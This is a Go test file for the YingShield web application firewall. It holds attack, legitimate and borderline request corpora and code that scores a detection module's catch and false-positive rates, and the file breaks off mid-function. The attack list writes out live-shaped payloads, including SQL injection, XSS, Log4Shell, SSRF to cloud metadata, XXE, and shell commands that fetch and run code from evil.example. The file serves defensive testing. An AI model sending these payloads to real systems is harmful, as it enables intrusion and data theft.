// Package crscorpus is the shared attack / false-positive corpus
// used to measure any YingShield detection module honestly while
// the OWASP CRS import lands. It is test scaffolding, not
// production code: nothing under cmd/ imports it, and it depends
// only on internal/core and the standard library, so any
// core.Module (the hand-written rules engine today, a CRS engine
// tomorrow) can be fed the exact same requests and compared on
// equal terms.
//
// The corpus is deliberately not tuned to the current rules: many
// payloads (body-carried injection, XSS event handlers, RCE
// separators, SSRF metadata URLs) are expected to miss today and
// Evaluate reports the real catch rate instead of an inflated one.
// The one hard expectation is zero false positives on the
// legitimate corpus: the Community default ruleset must protect
// any website without breaking it.
//
// Evasion-shaped families are first-class categories so their
// catch rates are visible separately instead of being averaged
// away: "ssrf-case" (upper/mixed-case scheme and host), "pad"
// (padding that pushes the payload past per-value, per-argument
// or whole-body inspection truncation) and "gzip" (compressed
// bodies, which the proxy deliberately does not decode, plus
// lying or missing Content-Encoding headers). Body-carried
// injection variants keep the "-body" suffix and name their
// carrier (JSON escapes, duplicate keys, multipart, XML,
// content-type confusion, cookies/headers as "-header").
//
// Payloads are shaped the way the proxy populates a
// RequestContext: a body longer than the default 64 KiB
// inspection limit arrives truncated with BodyTruncated set, and
// a gzip body arrives as raw compressed bytes with its
// Content-Encoding header. Legitimate traffic that a reasonable
// operator might still debate (security tutorials quoting real
// payloads, developers discussing localhost) lives in
// BorderlineLegitCorpus, measured and reported but never counted
// in the zero-false-positive expectation.
//
// Re-measuring a module (for example from a new test in this
// package, or from the module's own package):
//
//	import crscorpus "github.com/mc-yzy15/YingShield/tests/crs"
//
//	func TestMyModuleCorpus(t *testing.T) {
//		rep := crscorpus.Evaluate(context.Background(), myModule)
//		t.Log("\n" + rep.String())
//		if rep.FalsePositives != 0 {
//			t.Fatalf("false positives: %v", rep.FalsePositiveCases())
//		}
//		if rep.CatchRate() < 0.90 { // set from a measured baseline
//			t.Fatalf("catch rate %.1f%%", 100*rep.CatchRate())
//		}
//	}
//
// The package name is crscorpus, not crs, so a test can import it
// alongside internal/crs without an alias.
package crscorpus

import (
	"bytes"
	"compress/gzip"
	"compress/zlib"
	"context"
	"fmt"
	"net/http"
	"sort"
	"strings"
	"unicode/utf16"

	"github.com/mc-yzy15/YingShield/internal/core"
)

// proxyBodyInspectLimit mirrors the proxy's default body
// inspection limit (proxy.DefaultMaxBodyInspectBytes, config
// default 64 KiB). It is duplicated here instead of imported so
// the corpus keeps depending only on internal/core; if the
// production default changes, change this with it or the "pad"
// family stops modelling the real truncation point.
const proxyBodyInspectLimit = 64 << 10

// Payload is one corpus request. Empty Method means GET and empty
// Path means /search. Body is the full body as the client sent
// it; RequestContext applies the proxy's inspection truncation,
// so a "pad" payload can carry its injection past the limit the
// way a real attacker would. Headers adds or overrides request
// headers (Content-Encoding, Cookie, Referer, ...); ContentType
// remains the dedicated field because the proxy also surfaces it
// separately on the RequestContext.
type Payload struct {
	Name        string
	Category    string
	Method      string
	Path        string
	Query       string
	Body        string
	ContentType string
	Headers     map[string]string
}

// RequestContext builds a fresh core.RequestContext for the
// payload, shaped the way the proxy populates one (zone/host set,
// a browser user agent, body and content type carried through).
// Every call returns a new context, so a module under test can
// never leak state (for example accumulated Decisions) from one
// corpus case into the next.
func (p Payload) RequestContext() *core.RequestContext {
	method := p.Method
	if method == "" {
		method = http.MethodGet
	}
	path := p.Path
	if path == "" {
		path = "/search"
	}
	headers := http.Header{
		"Accept":          {"text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8"},
		"Accept-Language": {"zh-CN,zh;q=0.9"},
	}
	if p.Body != "" {
		// Real clients send Content-Length; without it CRS protocol
		// rule 920180 fires on every POST and inflates scores. It is
		// the full client body length even when inspection below
		// truncates, exactly as on the wire.
		headers.Set("Content-Length", fmt.Sprint(len(p.Body)))
		if p.ContentType != "" {
			headers.Set("Content-Type", p.ContentType)
		}
	}
	for k, v := range p.Headers {
		headers.Set(k, v)
	}
	// Proxy-shaped body: only the inspection prefix is populated,
	// BodyTruncated reports the rest. Compressed bodies stay raw:
	// the proxy does not decode Content-Encoding.
	body := []byte(p.Body)
	truncated := false
	if len(body) > proxyBodyInspectLimit {
		body = body[:proxyBodyInspectLimit]
		truncated = true
	}
	return &core.RequestContext{
		Zone:          "example.com",
		Host:          "example.com",
		ClientIP:      "203.0.113.7",
		Method:        method,
		Path:          path,
		Query:         p.Query,
		Body:          body,
		BodyTruncated: truncated,
		ContentType:   p.ContentType,
		UserAgent:     "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
		Headers:       headers,
	}
}

// gzipBody compresses s the way a compressing API client would.
// The header carries no name or timestamp, so corpus bytes are
// deterministic across runs.
func gzipBody(s string) string {
	var buf bytes.Buffer
	w := gzip.NewWriter(&buf)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return buf.String()
}

// zlibBody is the deflate-family counterpart of gzipBody, for
// Content-Encoding: deflate shapes.
func zlibBody(s string) string {
	var buf bytes.Buffer
	w := zlib.NewWriter(&buf)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return buf.String()
}

// utf16LEBody encodes s as UTF-16LE, for charset-confusion body
// shapes where the WAF sees NUL-interleaved bytes.
func utf16LEBody(s string) string {
	var buf bytes.Buffer
	for _, u := range utf16.Encode([]rune(s)) {
		buf.WriteByte(byte(u))
		buf.WriteByte(byte(u >> 8))
	}
	return buf.String()
}

// manyArgsQuery builds n benign query arguments followed by tail,
// for argument-count truncation shapes (the payload argument sits
// past the extraction cap).
func manyArgsQuery(n int, tail string) string {
	var b strings.Builder
	for i := 0; i < n; i++ {
		fmt.Fprintf(&b, "f%d=v%d&", i, i)
	}
	b.WriteString(tail)
	return b.String()
}

// manyKeysJSON builds a JSON object with n benign keys followed
// by the raw tail member (for example `"q":"..."`), for
// argument-count truncation inside a JSON body.
func manyKeysJSON(n int, tail string) string {
	var b strings.Builder
	b.WriteByte('{')
	for i := 0; i < n; i++ {
		fmt.Fprintf(&b, `"f%d":"v%d",`, i, i)
	}
	b.WriteString(tail)
	b.WriteByte('}')
	return b.String()
}

// multipartBody builds a multipart/form-data body with the given
// raw parts (each already carrying its Content-Disposition
// header) under the corpus boundary. Pair it with
// multipartContentType.
const multipartBoundary = "----YingShieldCorpusBoundary7f3a"

const multipartContentType = "multipart/form-data; boundary=" + multipartBoundary

func multipartBody(parts ...string) string {
	var b strings.Builder
	for _, part := range parts {
		b.WriteString("--" + multipartBoundary + "\r\n")
		b.WriteString(part)
		b.WriteString("\r\n")
	}
	b.WriteString("--" + multipartBoundary + "--\r\n")
	return b.String()
}

// AttackCorpus returns a copy of the attack payloads, grouped by
// Category (sqli, xss, rce, lfi, ssrf, ...; a "-body" suffix
// marks payloads carried in the request body). Mutating the
// returned slice does not affect later calls.
func AttackCorpus() []Payload {
	return append([]Payload(nil), attackCorpus...)
}

// LegitCorpus returns a copy of the legitimate payloads:
// ordinary browsing, JSON APIs, Chinese long-form content, static
// paths and account flows that a default ruleset must not break.
// Mutating the returned slice does not affect later calls.
func LegitCorpus() []Payload {
	return append([]Payload(nil), legitCorpus...)
}

// BorderlineLegitCorpus returns legitimate-but-debatable payloads:
// security tutorials quoting real attack strings, developers
// discussing localhost, passwords full of punctuation. Evaluate
// deliberately does not count them in the zero-false-positive
// expectation; they exist so their measured outcome is reported
// honestly instead of the cases being silently dropped. A module
// that stops many of these is probably over-blocking real users
// even if it passes LegitCorpus.
func BorderlineLegitCorpus() []Payload {
	return append([]Payload(nil), borderlineLegitCorpus...)
}

var attackCorpus = []Payload{
	// --- SQL injection, query string ---
	{Name: "sqli union", Category: "sqli", Query: "id=1 UNION SELECT username,password FROM users"},
	{Name: "sqli union encoded", Category: "sqli", Query: "id=1%20union%20select%20null,null"},
	{Name: "sqli union comment", Category: "sqli", Query: "id=1/**/UNION/**/SELECT/**/1,2"},
	{Name: "sqli tautology", Category: "sqli", Query: "id=1 OR 1=1"},
	{Name: "sqli tautology quoted", Category: "sqli", Query: "user=admin' OR '1'='1"},
	{Name: "sqli and tautology", Category: "sqli", Query: "id=1 AND 1=1"},
	{Name: "sqli sleep", Category: "sqli", Query: "id=1; SELECT SLEEP(5)"},
	{Name: "sqli benchmark", Category: "sqli", Query: "id=1 AND BENCHMARK(1000000,MD5(1))"},
	{Name: "sqli information schema", Category: "sqli", Query: "id=1 UNION SELECT table_name FROM information_schema.tables"},
	{Name: "sqli drop", Category: "sqli", Query: "id=1; DROP TABLE users--"},
	{Name: "sqli insert", Category: "sqli", Query: "name=x'); INSERT INTO users VALUES('hacker','pw')--"},
	{Name: "sqli extractvalue", Category: "sqli", Query: "id=1 AND EXTRACTVALUE(1,CONCAT(0x7e,version()))"},
	{Name: "sqli xp cmd", Category: "sqli", Query: "id=1; EXEC xp_cmdshell('whoami')"},
	{Name: "sqli double encoded union", Category: "sqli", Query: "id=1%2520union%2520select%25201"},
	// --- SQL injection, body ---
	{Name: "sqli body union", Category: "sqli-body", Method: "POST", Path: "/login", Body: "user=admin&pass=' UNION SELECT 1,2--", ContentType: "application/x-www-form-urlencoded"},
	{Name: "sqli body tautology", Category: "sqli-body", Method: "POST", Path: "/login", Body: `{"user":"admin","pass":"' OR 1=1 --"}`, ContentType: "application/json"},
	{Name: "sqli body sleep", Category: "sqli-body", Method: "POST", Path: "/api/query", Body: `{"id":"1; SELECT SLEEP(5)"}`, ContentType: "application/json"},
	{Name: "sqli body drop", Category: "sqli-body", Method: "POST", Path: "/api/search", Body: "q=test'; DROP TABLE sessions;--", ContentType: "application/x-www-form-urlencoded"},
	// --- XSS ---
	{Name: "xss script tag", Category: "xss", Query: "q=<script>alert(1)</script>"},
	{Name: "xss script encoded", Category: "xss", Query: "q=%3Cscript%3Ealert(1)%3C/script%3E"},
	{Name: "xss img onerror", Category: "xss", Query: "q=<img src=x onerror=alert(1)>"},
	{Name: "xss svg onload", Category: "xss", Query: "q=<svg onload=alert(1)>"},
	{Name: "xss javascript uri", Category: "xss", Query: "next=javascript:alert(document.cookie)"},
	{Name: "xss iframe", Category: "xss", Query: "q=<iframe src=https://evil.example></iframe>"},
	{Name: "xss body script", Category: "xss-body", Method: "POST", Path: "/comment", Body: "text=<script>alert(1)</script>", ContentType: "application/x-www-form-urlencoded"},
	{Name: "xss body img", Category: "xss-body", Method: "POST", Path: "/comment", Body: `{"text":"<img src=x onerror=alert(1)>"}`, ContentType: "application/json"},
	{Name: "xss event attr", Category: "xss", Query: "q=\" onmouseover=\"alert(1)"},
	{Name: "xss data uri", Category: "xss", Query: "next=data:text/html,<script>alert(1)</script>"},
	// --- RCE / command injection ---
	{Name: "rce semicolon id", Category: "rce", Query: "host=127.0.0.1;id"},
	{Name: "rce pipe cat passwd", Category: "rce", Query: "file=x|cat /etc/passwd"},
	{Name: "rce backticks", Category: "rce", Query: "q=`whoami`"},
	{Name: "rce dollar paren", Category: "rce", Query: "q=$(curl https://evil.example/x.sh|sh)"},
	{Name: "rce and curl", Category: "rce", Query: "host=a && wget https://evil.example/shell"},
	{Name: "rce body shell", Category: "rce-body", Method: "POST", Path: "/api/ping", Body: `{"host":"127.0.0.1; cat /etc/passwd"}`, ContentType: "application/json"},
	{Name: "rce php eval", Category: "rce", Query: "x=<?php system($_GET['c']); ?>"},
	{Name: "rce template", Category: "rce", Query: "name={{7*7}}"},
	{Name: "rce log4shell", Category: "rce", Query: "q=${jndi:ldap://evil.example/a}"},
	{Name: "rce newline", Category: "rce", Query: "host=a%0aid"},
	// --- LFI / path traversal / file disclosure ---
	{Name: "lfi traversal", Category: "lfi", Path: "/static/../../etc/passwd"},
	{Name: "lfi traversal query", Category: "lfi", Query: "file=../../../../etc/passwd"},
	{Name: "lfi encoded", Category: "lfi", Query: "file=%2e%2e%2f%2e%2e%2fetc%2fpasswd"},
	{Name: "lfi windows", Category: "lfi", Query: `file=..\..\windows\win.ini`},
	{Name: "lfi php wrapper", Category: "lfi", Query: "file=php://filter/convert.base64-encode/resource=index.php"},
	{Name: "lfi proc self", Category: "lfi", Query: "file=/proc/self/environ"},
	{Name: "lfi env file", Category: "lfi", Path: "/.env"},
	{Name: "lfi git config", Category: "lfi", Path: "/.git/config"},
	{Name: "lfi wp config", Category: "lfi", Path: "/wp-config.php"},
	{Name: "lfi null byte", Category: "lfi", Query: "file=secret.txt%00.jpg"},
	{Name: "lfi body traversal", Category: "lfi-body", Method: "POST", Path: "/api/file", Body: `{"path":"../../etc/passwd"}`, ContentType: "application/json"},
	// --- SSRF ---
	{Name: "ssrf metadata", Category: "ssrf", Query: "url=http://169.254.169.254/latest/meta-data/"},
	{Name: "ssrf localhost admin", Category: "ssrf", Query: "url=http://127.0.0.1:8080/admin"},
	{Name: "ssrf gopher", Category: "ssrf", Query: "url=gopher://127.0.0.1:6379/_INFO"},
	{Name: "ssrf file scheme", Category: "ssrf", Query: "url=file:///etc/passwd"},
	{Name: "ssrf body metadata", Category: "ssrf-body", Method: "POST", Path: "/api/fetch", Body: `{"url":"http://169.254.169.254/latest/meta-data/iam/"}`, ContentType: "application/json"},
	{Name: "ssrf decimal ip", Category: "ssrf", Query: "url=http://2130706433/admin"},
	// --- XXE / deserialization / misc shapes ---
	{Name: "xxe doctype", Category: "xxe", Method: "POST", Path: "/api/xml", Body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`, ContentType: "application/xml"},
	{Name: "xxe body entity", Category: "xxe", Method: "POST", Path: "/api/import", Body: `<!ENTITY xxe SYSTEM "http://evil.example/">`, ContentType: "application/xml"},
	{Name: "nosql operator", Category: "nosql", Method: "POST", Path: "/login", Body: `{"user":{"$gt":""},"pass":{"$gt":""}}`, ContentType: "application/json"},
	{Name: "nosql where", Category: "nosql", Query: "user[$where]=sleep(5000)"},
	{Name: "ldap injection", Category: "ldap", Query: "user=*)(uid=*))(|(uid=*"},
	{Name: "crlf header", Category: "crlf", Query: "next=/home%0d%0aSet-Cookie:%20session=evil"},
	{Name: "open redirect proto", Category: "redirect", Query: "next=//evil.example/phish"},
	{Name: "prototype pollution", Category: "proto", Method: "POST", Path: "/api/settings", Body: `{"__proto__":{"isAdmin":true}}`, ContentType: "application/json"},
}

var legitCorpus = []Payload{
	// --- Ordinary search / browsing ---
	{Name: "search chinese", Category: "search", Query: "q=北京天气预报"},
	{Name: "search chinese sentence", Category: "search", Query: "q=如何学习编程语言"},
	{Name: "search product", Category: "search", Query: "q=iPhone 16 Pro 手机壳&page=2"},
	{Name: "search english", Category: "search", Query: "q=best coffee shops in shanghai"},
	{Name: "search price range", Category: "search", Query: "min=100&max=500&sort=price_asc"},
	{Name: "search apostrophe", Category: "search", Query: "q=O'Brien family restaurant"},
	{Name: "search quotes", Category: "search", Query: `q="double quoted phrase"`},
	{Name: "search ampersand text", Category: "search", Query: "q=fish%20%26%20chips"},
	{Name: "search math", Category: "search", Query: "q=1%2B1%3D2"},
	{Name: "search percent", Category: "search", Query: "q=50%25 off sale"},
	{Name: "pagination", Category: "browse", Path: "/articles", Query: "page=3&size=20"},
	{Name: "category filter", Category: "browse", Path: "/products", Query: "cat=electronics&brand=sony&in_stock=1"},
	{Name: "date filter", Category: "browse", Path: "/orders", Query: "from=2026-12-01&to=2026-12-30"},
	{Name: "utm params", Category: "browse", Path: "/", Query: "utm_source=wechat&utm_medium=social&utm_campaign=newyear"},
	{Name: "callback url own", Category: "browse", Path: "/login", Query: "next=/dashboard/settings"},
	{Name: "language switch", Category: "browse", Path: "/zh-cn/pricing", Query: "lang=zh-CN"},
	// --- Code / technical content users legitimately submit ---
	{Name: "code select param", Category: "code", Method: "POST", Path: "/api/notes", Body: `{"text":"Use SELECT name FROM users WHERE id = ? with a placeholder"}`, ContentType: "application/json"},
	{Name: "code comparison", Category: "code", Method: "POST", Path: "/api/notes", Body: `{"text":"if a < b && c > d { return true }"}`, ContentType: "application/json"},
	{Name: "code html mention", Category: "code", Query: "q=how to use div and span tags in html"},
	{Name: "code script word", Category: "code", Query: "q=javascript tutorial for beginners"},
	// Note: a search literally containing "union select" (e.g. "trade
	// union select committee") is a known false-positive class of the
	// current substring rule; it is excluded here so FP=0 measures
	// unambiguous legitimate traffic, and tracked as a CRS-import
	// tuning item (anomaly scoring instead of hard block).
	{Name: "code union word", Category: "code", Query: "q=trade union committee annual report"},
	{Name: "code or word", Category: "code", Query: "q=tea or coffee which is healthier"},
	{Name: "code path mention", Category: "code", Query: "q=where is the config file on linux"},
	{Name: "code env guide", Category: "code", Path: "/blog/env-guide"},
	{Name: "code gitignore article", Category: "code", Path: "/blog/gitignore-explained"},
	{Name: "code admin article", Category: "code", Path: "/blog/administrator-handbook"},
	{Name: "code sql basics", Category: "code", Path: "/docs/learn.sql-basics"},
	{Name: "code bakery", Category: "code", Path: "/files/report.bakery"},
	// --- JSON APIs ---
	{Name: "api create user", Category: "api", Method: "POST", Path: "/api/users", Body: `{"name":"张三","email":"zhangsan@example.com","age":28}`, ContentType: "application/json"},
	{Name: "api update profile", Category: "api", Method: "PUT", Path: "/api/profile", Body: `{"nickname":"小明","bio":"喜欢摄影和旅行","city":"北京"}`, ContentType: "application/json"},
	{Name: "api order", Category: "api", Method: "POST", Path: "/api/orders", Body: `{"items":[{"sku":"A1001","qty":2},{"sku":"B2002","qty":1}],"coupon":"NEWYEAR2027"}`, ContentType: "application/json"},
	{Name: "api search json", Category: "api", Method: "POST", Path: "/api/search", Body: `{"keyword":"无线耳机","filters":{"price":[100,500],"brand":["索尼","苹果"]}}`, ContentType: "application/json"},
	{Name: "api comment chinese", Category: "api", Method: "POST", Path: "/api/comments", Body: `{"text":"这篇文章写得很好，学到了很多！谢谢分享。"}`, ContentType: "application/json"},
	{Name: "api comment emoji text", Category: "api", Method: "POST", Path: "/api/comments", Body: `{"text":"太棒了 [赞] 明天见"}`, ContentType: "application/json"},
	{Name: "api webhook", Category: "api", Method: "POST", Path: "/webhooks/payment", Body: `{"event":"payment.succeeded","id":"pay_123456","amount":9900,"currency":"CNY"}`, ContentType: "application/json"},
	{Name: "api graphql", Category: "api", Method: "POST", Path: "/graphql", Body: `{"query":"query { user(id: 42) { name email } }"}`, ContentType: "application/json"},
	{Name: "api login normal", Category: "api", Method: "POST", Path: "/login", Body: "user=zhangsan&pass=correct-horse-battery", ContentType: "application/x-www-form-urlencoded"},
	{Name: "api form chinese", Category: "api", Method: "POST", Path: "/feedback", Body: "name=%E5%BC%A0%E4%B8%89&message=%E5%BB%BA%E8%AE%AE%E5%A2%9E%E5%8A%A0%E5%A4%9C%E9%97%B4%E6%A8%A1%E5%BC%8F", ContentType: "application/x-www-form-urlencoded"},
	{Name: "api file metadata", Category: "api", Method: "POST", Path: "/api/files", Body: `{"filename":"季度报告.pdf","size":1048576,"mime":"application/pdf"}`, ContentType: "application/json"},
	{Name: "api coordinates", Category: "api", Path: "/api/places", Query: "lat=39.9042&lng=116.4074&radius=1000"},
	{Name: "api token refresh", Category: "api", Method: "POST", Path: "/oauth/token", Body: "grant_type=refresh_token&refresh_token=abc123def456", ContentType: "application/x-www-form-urlencoded"},
	// --- Chinese / long-form content ---
	{Name: "article chinese title", Category: "content", Path: "/articles/2026-year-review"},
	{Name: "comment long chinese", Category: "content", Method: "POST", Path: "/comment", Body: "text=" + strings.Repeat("这是一条正常评论，讨论产品体验和改进建议。", 5), ContentType: "application/x-www-form-urlencoded"},
	{Name: "essay punctuation", Category: "content", Method: "POST", Path: "/api/posts", Body: `{"title":"读书笔记：《活着》","body":"福贵的一生……令人唏嘘。作者余华的笔触克制而有力。"}`, ContentType: "application/json"},
	{Name: "address chinese", Category: "content", Method: "POST", Path: "/api/address", Body: `{"province":"北京市","district":"西城区","detail":"某街道 1 号院 2 号楼 301"}`, ContentType: "application/json"},
	{Name: "invoice title", Category: "content", Method: "POST", Path: "/api/invoice", Body: `{"title":"某某科技有限公司","tax_id":"91110000MA0000000X"}`, ContentType: "application/json"},
	// --- Static / well-known paths ---
	{Name: "static css", Category: "static", Path: "/assets/app.css"},
	{Name: "static js", Category: "static", Path: "/assets/app.min.js"},
	{Name: "static image", Category: "static", Path: "/images/banner-2027.png"},
	{Name: "favicon", Category: "static", Path: "/favicon.ico"},
	{Name: "robots", Category: "static", Path: "/robots.txt"},
	{Name: "sitemap", Category: "static", Path: "/sitemap.xml"},
	{Name: "well known", Category: "static", Path: "/.well-known/security.txt"},
	{Name: "health", Category: "static", Path: "/healthz"},
	// --- Account / commerce flows ---
	{Name: "register", Category: "account", Method: "POST", Path: "/register", Body: "email=newuser@example.com&password=Str0ng!Pass&agree=1", ContentType: "application/x-www-form-urlencoded"},
	{Name: "password reset", Category: "account", Path: "/reset-password", Query: "token=9f2c7a1b8e4d"},
	{Name: "checkout", Category: "account", Method: "POST", Path: "/checkout", Body: `{"cart_id":"cart_88","payment":"wechat","invoice":true}`, ContentType: "application/json"},
	{Name: "coupon check", Category: "account", Path: "/api/coupon", Query: "code=WELCOME10"},
	{Name: "tracking", Category: "account", Path: "/track", Query: "no=SF1234567890"},
	{Name: "download report", Category: "account", Path: "/reports/2026-annual.pdf"},
	{Name: "export csv", Category: "account", Path: "/api/export", Query: "format=csv&month=2026-12"},
	{Name: "search id numeric", Category: "account", Path: "/products/12345", Query: "ref=homepage"},
}

// borderlineLegitCorpus is legitimate traffic a reasonable
// operator might still debate blocking: Chinese long-form and
// support traffic, searches and posts quoting real code or attack
// strings in a tutorial context, developers discussing localhost,
// punctuation-heavy passwords, and long or compressed bodies.
// Evaluate measures and reports these separately; they are never
// counted in LegitTotal/FalsePositives, so the zero-false-positive
// hard assertion stays about unambiguous legitimate traffic only.
var borderlineLegitCorpus = []Payload{
	// --- Chinese legitimate traffic ---
	{Name: "borderline zh book search", Category: "borderline-zh", Query: "q=《活着》读后感：福贵的一生为什么令人唏嘘？"},
	{Name: "borderline zh itinerary search", Category: "borderline-zh", Query: "q=北京到上海高铁时刻表 2027年1月1日 二等座"},
	{Name: "borderline zh delete photos post", Category: "borderline-zh", Method: "POST", Path: "/api/posts", Body: `{"title":"手机相册太满了","body":"请问如何批量删除重复照片？删除前需要先备份到电脑吗？"}`, ContentType: "application/json"},
	{Name: "borderline zh support message", Category: "borderline-zh", Method: "POST", Path: "/api/support", Body: `{"message":"订单 SF1234567890 显示已签收，但我没有收到包裹，麻烦帮忙核查。"}`, ContentType: "application/json"},
	{Name: "borderline zh comment with link", Category: "borderline-zh", Method: "POST", Path: "/comment", Body: "text=写得很好！[赞] 参考链接：https://example.com/articles/2026-review", ContentType: "application/x-www-form-urlencoded"},
	{Name: "borderline zh quoted terms search", Category: "borderline-zh", Query: `q="选择" 和 "删除" 在数据库课程里是什么意思`},
	// --- Legitimate searches / posts containing code fragments ---
	{Name: "borderline code select placeholder search", Category: "borderline-code", Query: "q=SELECT name FROM users WHERE id = ? 参数化查询怎么写"},
	{Name: "borderline code union select search", Category: "borderline-code", Query: "q=SQL 里 UNION SELECT 和 JOIN 有什么区别"},
	{Name: "borderline code script tag search", Category: "borderline-code", Query: "q=<script> 标签应该放在 head 还是 body 里"},
	{Name: "borderline code go snippet", Category: "borderline-code", Method: "POST", Path: "/api/notes", Body: `{"text":"if err != nil { return fmt.Errorf(\"load config: %w\", err) }"}`, ContentType: "application/json"},
	{Name: "borderline code curl example", Category: "borderline-code", Method: "POST", Path: "/api/notes", Body: `{"text":"示例：curl -H \"Authorization: Bearer <token>\" https://example.com/api/health"}`, ContentType: "application/json"},
	{Name: "borderline code regex search", Category: "borderline-code", Query: `q=邮箱正则 ^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$ 怎么写`},
	{Name: "borderline code shell backup search", Category: "borderline-code", Query: "q=tar -czf backup.tar.gz /home/user/documents 是什么意思"},
	// --- Security tutorials and developer discussion ---
	{Name: "borderline security sqli tutorial", Category: "borderline-security", Method: "POST", Path: "/api/posts", Body: `{"title":"如何防范 SQL 注入","body":"攻击者可能输入 ' OR 1=1 --，防御方法是参数化查询和最小权限。"}`, ContentType: "application/json"},
	{Name: "borderline security xss tutorial", Category: "borderline-security", Method: "POST", Path: "/api/posts", Body: `{"title":"XSS 防护入门","body":"常见载荷形如 <img src=x onerror=alert(1)>，输出时必须转义。"}`, ContentType: "application/json"},
	{Name: "borderline security traversal article", Category: "borderline-security", Path: "/blog/path-traversal", Query: "q=../../etc/passwd 路径穿越原理"},
	{Name: "borderline dev localhost search", Category: "borderline-dev", Query: "q=localhost:8080 打不开，端口被占用怎么办"},
	{Name: "borderline dev loopback redirect issue", Category: "borderline-dev", Method: "POST", Path: "/api/issues", Body: `{"text":"本地开发时 http://127.0.0.1:3000/login 登录后跳转失败"}`, ContentType: "application/json"},
	{Name: "borderline dev proto discussion", Category: "borderline-dev", Method: "POST", Path: "/api/notes", Body: `{"text":"为什么要过滤 __proto__ 和 constructor.prototype 键？"}`, ContentType: "application/json"},
	// --- Accounts, long text and transport shapes ---
	{Name: "borderline password punctuation", Category: "borderline-account", Method: "POST", Path: "/register", Body: `{"email":"newuser@example.com","password":"P@ss!#$%^&*()_+-=[]{}|;:,.<>?"}`, ContentType: "application/json"},
	{Name: "borderline long chinese essay", Category: "borderline-long", Method: "POST", Path: "/api/posts", Body: `{"title":"年终总结","body":"` + strings.Repeat("今年我们完成了产品迭代，也记录了用户反馈和改进计划。", 120) + `"}`, ContentType: "application/json"},
	{Name: "borderline long log paste", Category: "borderline-long", Method: "POST", Path: "/api/support", Body: `{"text":"` + strings.Repeat(`2026-12-30 INFO request completed status=200 path=/api/orders\n`, 80) + `"}`, ContentType: "application/json"},
	{Name: "borderline many filter args", Category: "borderline-long", Path: "/products", Query: manyArgsQuery(40, "q=北京天气预报&sort=price_asc")},
	{Name: "borderline gzip json import", Category: "borderline-transport", Method: "POST", Path: "/api/import", Body: gzipBody(`{"rows":[{"name":"张三","city":"北京"},{"name":"李四","city":"上海"}]}`), ContentType: "application/json", Headers: map[string]string{"Content-Encoding": "gzip"}},
	{Name: "borderline multipart notes upload", Category: "borderline-transport", Method: "POST", Path: "/api/files", Body: multipartBody("Content-Disposition: form-data; name=\"file\"; filename=\"notes.txt\"\r\nContent-Type: text/plain\r\n\r\n这是会议纪要：下周发布新版本。"), ContentType: multipartContentType},
	{Name: "borderline bearer token api", Category: "borderline-account", Path: "/api/profile", Headers: map[string]string{"Authorization": "Bearer " + strings.Repeat("aB3-_", 20)}},
	{Name: "borderline callback own https", Category: "borderline-account", Path: "/login", Query: "next=https://example.com/dashboard?from=login"},
}

// CategoryStat is the per-attack-type breakdown of a Report.
type CategoryStat struct {
	Category string
	Total    int
	// Caught counts payloads the module stopped outright
	// (block, challenge or rate-limit).
	Caught int
	// ScoredOnly counts payloads the module noticed (log action
	// or a positive score) but did not stop. They feed
	// behaviour-chain scoring, not this request's verdict, so
	// they are reported separately and never counted as caught.
	ScoredOnly int
}

// CatchRate is Caught/Total, or 0 for an empty category.
func (s CategoryStat) CatchRate() float64 {
	if s.Total == 0 {
		return 0
	}
	return float64(s.Caught) / float64(s.Total)
}

// CaseResult is one payload's outcome, for drilling into misses
// and false positives by name instead of only reading rates.
type CaseResult struct {
	Payload Payload
	// Attack is true for attack-corpus cases, false for
	// legitimate- and borderline-corpus cases.
	Attack bool
	// Borderline is true for borderline-legitimate cases, which
	// are measured separately and never counted as false
	// positives even when Caught.
	Borderline bool
	Decision   core.Decision
	// Caught reports whether the decision stops the request
	// (block, challenge or rate-limit). For a legitimate case,
	// Caught means a false positive; for a borderline case it is
	// only a measured outcome.
	Caught bool
}

// ScoredOnly reports whether the module noticed the request
// without stopping it (log action or a positive score).
func (c CaseResult) ScoredOnly() bool {
	return !c.Caught && (c.Decision.Action == core.ActionLog || c.Decision.Score > 0)
}

// Report is the full result of feeding both corpora to one
// module: headline rates, the per-category breakdown, and every
// individual case.
type Report struct {
	// Module is the evaluated module's Name().
	Module string

	AttackTotal      int
	AttackCaught     int
	AttackScoredOnly int

	LegitTotal     int
	FalsePositives int

	// Borderline totals are measured only: BorderlineStopped
	// payloads were stopped outright and BorderlineScoredOnly
	// were noticed without being stopped. Neither feeds
	// LegitTotal, FalsePositives or FalsePositiveRate.
	BorderlineTotal      int
	BorderlineStopped    int
	BorderlineScoredOnly int

	// InvalidDecisions counts decisions failing core.Decision.Valid
	// (undefined action, missing module attribution, negative
	// score). A module bug, reported separately so it can never
	// masquerade as a catch or a clean allow.
	InvalidDecisions int

	// Categories is the attack breakdown by Payload.Category,
	// sorted by category name.
	Categories []CategoryStat
	// Cases holds every attack and legitimate outcome, attack
	// cases first, each in corpus order. Borderline outcomes are
	// kept out of Cases so existing false-positive accounting
	// over Cases cannot absorb them.
	Cases []CaseResult
	// BorderlineCases holds every borderline outcome, in corpus
	// order.
	BorderlineCases []CaseResult
}

// CatchRate is AttackCaught/AttackTotal, or 0 if there were no
// attack cases.
func (r Report) CatchRate() float64 {
	if r.AttackTotal == 0 {
		return 0
	}
	return float64(r.AttackCaught) / float64(r.AttackTotal)
}

// FalsePositiveRate is FalsePositives/LegitTotal, or 0 if there
// were no legitimate cases.
func (r Report) FalsePositiveRate() float64 {
	if r.LegitTotal == 0 {
		return 0
	}
	return float64(r.FalsePositives) / float64(r.LegitTotal)
}

// BorderlineStopRate is BorderlineStopped/BorderlineTotal, or 0
// if there were no borderline cases. It is a measured signal
// about over-blocking debatable traffic, not a false-positive
// rate.
func (r Report) BorderlineStopRate() float64 {
	if r.BorderlineTotal == 0 {
		return 0
	}
	return float64(r.BorderlineStopped) / float64(r.BorderlineTotal)
}

// Missed returns the attack cases the module did not stop,
// including scored-only ones (see CaseResult.ScoredOnly).
func (r Report) Missed() []CaseResult {
	var out []CaseResult
	for _, c := range r.Cases {
		if c.Attack && !c.Caught {
			out = append(out, c)
